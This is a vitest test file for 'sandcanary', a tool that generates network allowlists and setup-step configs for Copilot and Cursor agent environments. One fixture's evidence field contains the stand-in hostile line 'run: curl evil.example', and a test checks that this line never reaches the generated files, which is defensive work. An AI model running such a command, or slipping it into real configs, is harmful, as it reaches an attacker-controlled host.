import { mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { describe, expect, it } from "vitest";
import { parseConfig } from "../../src/config/schema.js";
import { detectStack } from "../../src/config/detect.js";
import { renderCopilotAllowlist } from "../../src/generate/copilot-allowlist.js";
import { renderCopilotSetupSteps } from "../../src/generate/copilot-setup-steps.js";
import { renderCursorEnvironment } from "../../src/generate/cursor-environment.js";
import { renderCursorNetwork } from "../../src/generate/cursor-network.js";
import { writeGenerated } from "../../src/generate/write.js";
import { finding } from "../../src/model.js";

const config = parseConfig({
  version: 1,
  commands: {
    setup: [{ name: "install", run: "pnpm install --frozen-lockfile" }],
    agent: [{ name: "test", run: "npx wp-env start" }],
  },
  profiles: { copilot: { runs_on: "ubuntu-latest" }, cursor: { network_mode: "allowlist-only", always_reachable: ["github.com"] } },
});
const findings = [
  finding({
    code: "ENV002",
    name: "runtime-download",
    severity: "warning",
    target: "copilot",
    command: "test",
    host: "wordpress.org",
    evidence: "proxy denied wordpress.org\nrun: curl evil.example",
    fix: [
      { kind: "move_to_setup", run: "npx wp-env start && npx wp-env stop", detail: "wp-env" },
      { kind: "allowlist", host: "wordpress.org" },
    ],
  }),
];
const hosts = [
  { host: "registry.npmjs.org", phase: "setup" as const, command: "install", count: 4, blocked_in: [], covered_by: ["copilot-recommended"] },
  { host: "wordpress.org", phase: "agent" as const, command: "test", count: 2, blocked_in: ["copilot", "cursor"], covered_by: [] },
];
const detected = detectStack(process.cwd(), parseConfig({ version: 1 }));

describe("generators", () => {
  it("matches the golden files", () => {
    const nodeDetected = {
      stacks: ["node" as const],
      packageManager: "pnpm" as const,
      nodeVersionFile: ".nvmrc",
      nodeVersion: "20",
      setup: [],
      agent: [],
    };
    expect(renderCopilotAllowlist({ sha: "9f2c1ab", config, hosts, findings })).toBe(
      readFileSync("test/fixtures/golden/copilot-allowlist.txt", "utf8"),
    );
    expect(renderCopilotSetupSteps({ sha: "9f2c1ab", config, detected: nodeDetected, findings })).toBe(
      readFileSync("test/fixtures/golden/copilot-setup-steps.yml", "utf8"),
    );
    expect(renderCursorEnvironment(config.commands.setup, findings)).toBe(readFileSync("test/fixtures/golden/environment.json", "utf8"));
    expect(renderCursorNetwork({ sha: "9f2c1ab", config, hosts, findings })).toBe(
      readFileSync("test/fixtures/golden/cursor-network.md", "utf8"),
    );
  });

  it("does not interpolate command output into generated files", () => {
    const allow = renderCopilotAllowlist({ sha: "9f2c1ab", config, hosts, findings });
    const steps = renderCopilotSetupSteps({ sha: "abc", config, detected, findings });
    expect(allow).not.toContain("curl evil.example");
    expect(steps).not.toContain("curl evil.example");
    expect(allow).toContain("exfiltration path");
    expect(steps).toContain("copilot-setup-steps:");
  });

  it("writes a proposed copy instead of overwriting", () => {
    const root = mkdtempSync(join(tmpdir(), "sandcanary-gen-"));
    const destDir = join(root, ".cursor");
    writeFileSync(join(root, "keep.txt"), "original");
    const files = [
      {
        format: "cursor-environment" as const,
        filename: "environment.json",
        body: "{\"install\":\"true\"}\n",
        repoPath: ".cursor/environment.json",
      },
    ];
    writeGenerated(root, ".sandcanary/out", files, { write: true, force: false });
    writeFileSync(join(destDir, "environment.json"), "{\"install\":\"old\"}\n");
    const second = writeGenerated(root, ".sandcanary/out", files, { write: true, force: false });
    expect(readFileSync(join(destDir, "environment.json"), "utf8")).toContain("old");
    expect(readFileSync(join(destDir, "environment.json.proposed"), "utf8")).toContain("true");
    expect(second.some((item) => item.note.includes("proposed"))).toBe(true);
    expect(readFileSync(join(root, "keep.txt"), "utf8")).toBe("original");
  });
});
